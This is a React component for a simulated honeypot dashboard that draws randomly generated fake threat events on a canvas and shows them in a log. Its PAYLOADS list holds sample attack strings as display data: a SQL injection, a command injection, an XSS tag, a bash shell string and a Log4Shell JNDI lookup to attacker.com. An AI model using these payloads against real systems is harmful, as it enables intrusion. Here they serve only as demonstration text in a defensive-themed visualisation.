import React, { useState, useEffect, useRef } from 'react';
import { Shield, Radio, Activity, AlertCircle, RefreshCw, Layers, Check, X, ShieldAlert } from 'lucide-react';
import { motion } from 'motion/react';

interface ThreatEvent {
  id: string;
  sourceIp: string;
  country: string;
  protocol: 'TCP' | 'UDP' | 'ICMP' | 'HTTP-POST';
  payload: string;
  port: number;
  threatLevel: 'INFO' | 'MEDIUM' | 'HIGH' | 'CRITICAL';
  timestamp: string;
  coordinates: { x: number; y: number };
}

const COUNTRIES = ['United States', 'Germany', 'China', 'Russia', 'Brazil', 'Netherlands', 'United Kingdom', 'India', 'Ukraine'];
const PROTOCOLS: ('TCP' | 'UDP' | 'ICMP' | 'HTTP-POST')[] = ['TCP', 'UDP', 'ICMP', 'HTTP-POST'];
const THREAT_LEVELS: ('INFO' | 'MEDIUM' | 'HIGH' | 'CRITICAL')[] = ['INFO', 'MEDIUM', 'HIGH', 'CRITICAL'];
const PAYLOADS = [
  'SELECT * FROM users WHERE username = \'admin\' --',
  'ping -c 4 127.0.0.1; chmod +x /tmp/payload',
  'GET /wp-admin/install.php HTTP/1.1',
  'SYN Flood packet burst (1240 bytes)',
  'SSH Tunnel password guess attack',
  'XSS reflection vector <script>alert(1)</script>',
  'Remote Code Execution attempt: /bin/bash -i',
  'Log4j Shell: ${jndi:ldap://attacker.com/a}',
  'CSRF state alteration exploit token bypass'
];

export default function NetworkHoneypot() {
  const [activeThreats, setActiveThreats] = useState<ThreatEvent[]>([]);
  const [firewallActive, setFirewallActive] = useState(true);
  const [scanSpeed, setScanSpeed] = useState<number>(3000); // ms
  const [stats, setStats] = useState({
    deflected: 14209,
    luresEngaged: 8,
    averageLatency: 4.2,
    threatIndex: 12.8,
  });
  
  const [selectedThreat, setSelectedThreat] = useState<ThreatEvent | null>(null);
  const canvasRef = useRef<HTMLCanvasElement | null>(null);

  // Generate initial random threats
  useEffect(() => {
    const list: ThreatEvent[] = [];
    for (let i = 0; i < 6; i++) {
      list.push(generateRandomThreat(i.toString()));
    }
    setActiveThreats(list);
  }, []);

  // Threat Event Generator
  const generateRandomThreat = (idOverride?: string): ThreatEvent => {
    const id = idOverride || `threat-${Math.random().toString(36).substr(2, 9)}`;
    const randomIp = `${Math.floor(Math.random() * 223) + 1}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 255)}.${Math.floor(Math.random() * 254) + 1}`;
    const country = COUNTRIES[Math.floor(Math.random() * COUNTRIES.length)];
    const protocol = PROTOCOLS[Math.floor(Math.random() * PROTOCOLS.length)];
    const threatLevel = THREAT_LEVELS[Math.floor(Math.random() * THREAT_LEVELS.length)];
    const payload = PAYLOADS[Math.floor(Math.random() * PAYLOADS.length)];
    const port = [22, 80, 443, 3306, 8080, 23, 445][Math.floor(Math.random() * 7)];
    
    return {
      id,
      sourceIp: randomIp,
      country,
      protocol,
      payload,
      port,
      threatLevel,
      timestamp: new Date().toLocaleTimeString(),
      coordinates: {
        x: Math.random() * 100, // percentage for visual positioning
        y: Math.random() * 100
      }
    };
  };

  // Live simulation tick
  useEffect(() => {
    const interval = setInterval(() => {
      if (!firewallActive) return;

      // Add new thread, remove oldest
      setActiveThreats(prev => {
        const updated = [generateRandomThreat(), ...prev.slice(0, 7)];
        return updated;
      });

      // Update stat curves
      setStats(prev => {
        const addition = Math.floor(Math.random() * 3) + 1;
        const indexShift = Number((Math.random() * 0.8 - 0.4).toFixed(2));
        return {
          deflected: prev.deflected + addition,
          luresEngaged: prev.luresEngaged,
          averageLatency: Number((4.0 + Math.random() * 0.5).toFixed(2)),
          threatIndex: Math.max(1, Number((prev.threatIndex + indexShift).toFixed(2)))
        };
      });
    }, scanSpeed);

    return () => clearInterval(interval);
  }, [scanSpeed, firewallActive]);

  // Canvas visual drawing effect
  useEffect(() => {
    const canvas = canvasRef.current;
    if (!canvas) return;
    const ctx = canvas.getContext('2d');
    if (!ctx) return;

    let animationFrameId: number;
    let width = (canvas.width = canvas.parentElement?.clientWidth || 600);
    let height = (canvas.height = canvas.parentElement?.clientHeight || 280);

    // Grid details
    const gridSpacing = 25;
    let scanLine = 0;

    // Handle Resize
    const handleResize = () => {
      if (!canvas) return;
      width = canvas.width = canvas.parentElement?.clientWidth || 600;
      height = canvas.height = canvas.parentElement?.clientHeight || 280;
    };
    window.addEventListener('resize', handleResize);

    const draw = () => {
      ctx.clearRect(0, 0, width, height);

      // Dark background accent
      ctx.fillStyle = 'rgba(6, 8, 20, 0.95)';
      ctx.fillRect(0, 0, width, height);

      // Draw cyber Grid Lines
      ctx.strokeStyle = 'rgba(0, 229, 255, 0.04)';
      ctx.lineWidth = 1;
      for (let x = 0; x < width; x += gridSpacing) {
        ctx.beginPath();
        ctx.moveTo(x, 0);
        ctx.lineTo(x, height);
        ctx.stroke();
      }
      for (let y = 0; y < height; y += gridSpacing) {
        ctx.beginPath();
        ctx.moveTo(0, y);
        ctx.lineTo(width, y);
        ctx.stroke();
      }

      // Live matrix sweeping line
      scanLine = (scanLine + 1) % height;
      const scanGrad = ctx.createLinearGradient(0, scanLine - 60, 0, scanLine);
      scanGrad.addColorStop(0, 'rgba(0, 255, 102, 0)');
      scanGrad.addColorStop(1, 'rgba(0, 255, 102, 0.08)');
      ctx.fillStyle = scanGrad;
      ctx.fillRect(0, Math.max(0, scanLine - 60), width, 60);

      ctx.strokeStyle = 'rgba(0, 255, 102, 0.25)';
      ctx.lineWidth = 1.5;
      ctx.beginPath();
      ctx.moveTo(0, scanLine);
      ctx.lineTo(width, scanLine);
      ctx.stroke();

      // Plot active threat targets with flashing nodes
      activeThreats.forEach((threat, idx) => {
        const xPos = (threat.coordinates.x / 100) * width;
        const yPos = (threat.coordinates.y / 100) * height;

        // Choose color based on threat level
        let color = '#22d3ee'; // cyan for info
        if (threat.threatLevel === 'MEDIUM') color = '#eab308'; // yellow
        if (threat.threatLevel === 'HIGH') color = '#f97316'; // orange
        if (threat.threatLevel === 'CRITICAL') color = '#ef4444'; // red

        // Pulse size based on index
        const pulseRatio = (Date.now() % 1500) / 1500;
        const radius = 4 + (1 - idx/8) * 4;

        // Draw outer pulse rings
        ctx.strokeStyle = color;
        ctx.lineWidth = 1;
        ctx.beginPath();
        ctx.arc(xPos, yPos, radius + pulseRatio * 15, 0, Math.PI * 2);
        ctx.stroke();

        // Draw crosshair around active node
        ctx.strokeStyle = `${color}40`;
        ctx.beginPath();
        ctx.moveTo(xPos - radius - 5, yPos);
        ctx.lineTo(xPos + radius + 5, yPos);
        ctx.moveTo(xPos, yPos - radius - 5);
        ctx.lineTo(xPos, yPos + radius + 5);
        ctx.stroke();

        // Draw node solid center
        ctx.fillStyle = color;
        ctx.beginPath();
        ctx.arc(xPos, yPos, radius, 0, Math.PI * 2);
        ctx.fill();

        // Draw trace connections to the core lure hub (center)
        ctx.strokeStyle = idx === 0 ? 'rgba(0,255,102,0.15)' : 'rgba(0,229,255,0.02)';
        ctx.lineWidth = 1;
        ctx.beginPath();
        ctx.moveTo(xPos, yPos);
        ctx.lineTo(width / 2, height / 2);
        ctx.stroke();

        // Label on first node (the newest)
        if (idx === 0) {
          ctx.fillStyle = '#00ff66';
          ctx.font = '9px monospace';
          ctx.fillText(`ANOMALY: ${threat.sourceIp}`, xPos + 10, yPos - 5);
        }
      });

      // Seeding central honeypot gateway node
      ctx.fillStyle = '#00ff66';
      ctx.shadowColor = '#00ff66';
      ctx.beginPath();
      ctx.arc(width / 2, height / 2, 7, 0, Math.PI * 2);
      ctx.fill();

      // Outer rings around lure hub
      ctx.strokeStyle = 'rgba(0, 255, 102, 0.2)';
      ctx.lineWidth = 1.5;
      ctx.beginPath();
      ctx.arc(width / 2, height / 2, 18, 0, Math.PI * 2);
      ctx.stroke();
      ctx.beginPath();
      ctx.arc(width / 2, height / 2, 35, 0, Math.PI * 2);
      ctx.setLineDash([4, 6]);
      ctx.stroke();
      ctx.setLineDash([]);

      animationFrameId = requestAnimationFrame(draw);
    };

    draw();

    return () => {
      window.removeEventListener('resize', handleResize);
      cancelAnimationFrame(animationFrameId);
    };
  }, [activeThreats]);

  return (
    <div className="bg-[#0b0f24] p-5 rounded-2xl border border-cyan-500/20 shadow-[0_4px_30px_rgba(0,0,0,0.4)] relative text-white" id="honeypot-telemetry-panel">
      {/* Visual cyber mesh layer */}
      <div className="absolute top-0 right-0 w-44 h-44 bg-green-500/5 rounded-full blur-3xl pointer-events-none" />

      {/* Header and Controls */}
      <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-4 border-b border-cyan-500/10 pb-4 mb-4">
        <div className="flex items-center space-x-3">
          <div className="p-2 bg-gradient-to-br from-green-500/10 to-cyan-500/10 rounded-lg border border-green-500/30">
            <Radio className="w-5 h-5 text-[#00ff66] animate-pulse" />
          </div>
          <div>
            <h3 className="font-display font-bold text-base flex items-center space-x-2">
              <span>Defensive Telemetry Network Map</span>
              <span className="text-[10px] uppercase font-mono px-1.5 py-0.5 bg-[#00ff66]/10 border border-[#00ff66]/40 text-[#00ff66] tracking-wider rounded-sm animate-pulse">
                Active Decoy Shield
              </span>
            </h3>
            <p className="text-gray-400 text-xs font-sans">
              Live-sweeping sandbox honeypot tracking global inbound reconnaissance scripts.
            </p>
          </div>
        </div>

        {/* Console Controls */}
        <div className="flex items-center space-x-3">
          <div className="flex items-center space-x-1 border border-white/5 bg-slate-950 p-1 rounded-lg">
            <button
              onClick={() => setScanSpeed(5000)}
              className={`px-2.5 py-1 text-[10px] font-mono rounded ${scanSpeed === 5000 ? 'bg-cyan-500/20 text-cyan-400 font-bold border border-cyan-500/30' : 'text-gray-400'}`}
            >
              SLOW
            </button>
            <button
              onClick={() => setScanSpeed(3000)}
              className={`px-2.5 py-1 text-[10px] font-mono rounded ${scanSpeed === 3000 ? 'bg-cyan-500/20 text-cyan-400 font-bold border border-cyan-500/30' : 'text-gray-400'}`}
            >
              REALTIME
            </button>
            <button
              onClick={() => setScanSpeed(1200)}
              className={`px-2.5 py-1 text-[10px] font-mono rounded ${scanSpeed === 1200 ? 'bg-red-500/15 text-red-400 font-bold border border-red-500/30' : 'text-gray-400'}`}
            >
              STRESS
            </button>
          </div>

          <button
            onClick={() => setFirewallActive(!firewallActive)}
            className={`flex items-center space-x-1.5 px-3 py-1.5 rounded-lg border text-xs font-mono transition-all ${
              firewallActive 
                ? 'bg-green-500/10 border-green-500/40 text-green-400 hover:bg-green-500/20'
                : 'bg-red-500/10 border-red-500/40 text-red-400 hover:bg-red-500/20'
            }`}
          >
            <Shield className="w-3.5 h-3.5" />
            <span>{firewallActive ? "SHIELD ACTIVE" : "SHIELD SUSPENDED"}</span>
          </button>
        </div>
      </div>

      {/* Cyber Grid Stats */}
      <div className="grid grid-cols-2 md:grid-cols-4 gap-4 mb-5">
        {[
          { label: 'ATTACKS REDIRECTED', value: stats.deflected.toLocaleString(), color: 'text-[#00ff66]', icon: Check },
          { label: 'HONEYPOT decoy gates', value: `${stats.luresEngaged} GATES`, color: 'text-[#00e5ff]', icon: Layers },
          { label: 'INBOUND DECOY LATENCY', value: `${stats.averageLatency} ms`, color: 'text-yellow-400', icon: Activity },
          { label: 'CURRENT RISK FACTOR', value: `${stats.threatIndex} / 20`, color: stats.threatIndex > 15 ? 'text-red-500 font-bold' : 'text-cyan-400', icon: AlertCircle }
        ].map((s, idx) => (
          <div key={idx} className="bg-slate-950 p-3 rounded-xl border border-white/5 font-mono">
            <span className="text-[9px] text-gray-500 block uppercase tracking-wider">{s.label}</span>
            <div className="flex items-baseline space-x-1.5 mt-1">
              <s.icon className={`w-3.5 h-3.5 ${s.color}`} />
              <span className={`text-base font-extrabold font-display leading-tight ${s.color}`}>{s.value}</span>
            </div>
          </div>
        ))}
      </div>

      {/* Grid Canvas and Inbound Logs */}
      <div className="grid grid-cols-1 lg:grid-cols-12 gap-5">
        
        {/* Canvas Display */}
        <div className="lg:col-span-7 bg-slate-950/80 rounded-xl border border-white/5 overflow-hidden relative min-h-[280px]">
          <canvas ref={canvasRef} className="w-full h-full block" />
          <div className="absolute bottom-2 left-2 flex items-center space-x-1.5 bg-slate-950/90 border border-white/15 px-2 py-1 rounded font-mono text-[9px] text-[#00ff66]">
            <span className="inline-block w-2 h-2 rounded-full bg-[#00ff66] animate-ping" />
            <span>TELEMETRY NODE FEED</span>
          </div>
        </div>

        {/* Log Viewer listing */}
        <div className="lg:col-span-5 flex flex-col justify-between space-y-4">
          <div className="bg-slate-950/80 p-4 rounded-xl border border-white/5 flex-grow overflow-hidden flex flex-col min-h-[220px]">
            <h4 className="font-mono text-xs font-bold text-gray-300 pb-2 mb-2 border-b border-white/5 uppercase tracking-wider flex items-center justify-between">
              <span>Threat Vector Feed Log</span>
              <span className="text-[10px] text-[#00ff66] lowercase">{activeThreats.length} entries</span>
            </h4>

            {/* Scrollable list */}
            <div className="space-y-2 overflow-y-auto max-h-[220px] scrollbar-thin pr-1 flex-grow font-mono text-[10px]">
              {activeThreats.map((threat) => {
                let badgeColor = "bg-cyan-500/10 border-cyan-500/30 text-cyan-400";
                if (threat.threatLevel === 'MEDIUM') badgeColor = "bg-yellow-500/10 border-yellow-500/30 text-yellow-400";
                if (threat.threatLevel === 'HIGH') badgeColor = "bg-orange-500/10 border-orange-500/30 text-orange-400";
                if (threat.threatLevel === 'CRITICAL') badgeColor = "bg-red-500/10 border-red-500/30 text-red-500 font-bold";

                return (
                  <div
                    key={threat.id}
                    onClick={() => {
                      setSelectedThreat(threat);
                      localStorage.setItem('stat_honeypot_analyzed', 'true');
                    }}
                    className={`p-2 rounded border transition-all cursor-pointer ${
                      selectedThreat?.id === threat.id
                        ? 'bg-[#16224f]/40 border-cyan-500/50 shadow-[0_0_10px_rgba(0,229,255,0.1)]'
                        : 'bg-[#060814] border-white/5 hover:border-cyan-500/30 hover:bg-slate-900/50'
                    }`}
                  >
                    <div className="flex justify-between items-center mb-1">
                      <span className="text-gray-300 text-xs font-bold">{threat.sourceIp}</span>
                      <span className={`px-1.5 py-0.5 rounded text-[8px] font-bold border ${badgeColor}`}>
                        {threat.threatLevel}
                      </span>
                    </div>
                    <div className="flex justify-between items-center text-gray-500 text-[9px]">
                      <span>{threat.country} • port {threat.port}</span>
                      <span className="italic">{threat.timestamp}</span>
                    </div>
                  </div>
                );
              })}
            </div>
          </div>

          {/* Detailed analysis of selected event */}
          <div className="bg-slate-950/60 p-3 rounded-lg border border-cyan-500/10 min-h-[100px] text-[10px] font-mono leading-relaxed relative overflow-hidden">
            <div className="absolute top-0 right-0 p-1 opacity-10">
              <ShieldAlert className="w-12 h-12 text-cyan-400" />
            </div>
            {selectedThreat ? (
              <div className="space-y-1">
                <div className="text-cyan-400 font-bold uppercase tracking-wider flex justify-between items-center pb-1 border-b border-cyan-500/10">
                  <span>MALICIOUS PAYLOAD ANALYSIS</span>
                  <span className="text-[8px] text-gray-400">{selectedThreat.protocol}</span>
                </div>
                <div className="text-[11px] font-bold text-gray-200 mt-1">IP: {selectedThreat.sourceIp} ({selectedThreat.country})</div>
                <div className="text-gray-400 mt-1">
                  Intrusion target matched filter rule. Redirected to isolated quarantine honeypot gate <span className="text-green-400">#GD-{selectedThreat.port}</span>.
                </div>
                <div className="bg-[#030510] border border-white/5 p-1.5 rounded text-[9px] text-[#00ff66] overflow-x-auto whitespace-pre break-all max-h-16 scrollbar-thin mt-1 select-all font-semibold">
                  {selectedThreat.payload}
                </div>
              </div>
            ) : (
              <div className="text-gray-500 text-center flex flex-col justify-center items-center h-full py-4 space-y-1">
                <AlertCircle className="w-5 h-5 text-gray-600 animate-pulse" />
                <span>Click any transaction block above for payload dissection.</span>
              </div>
            )}
          </div>
        </div>

      </div>
    </div>
  );
}
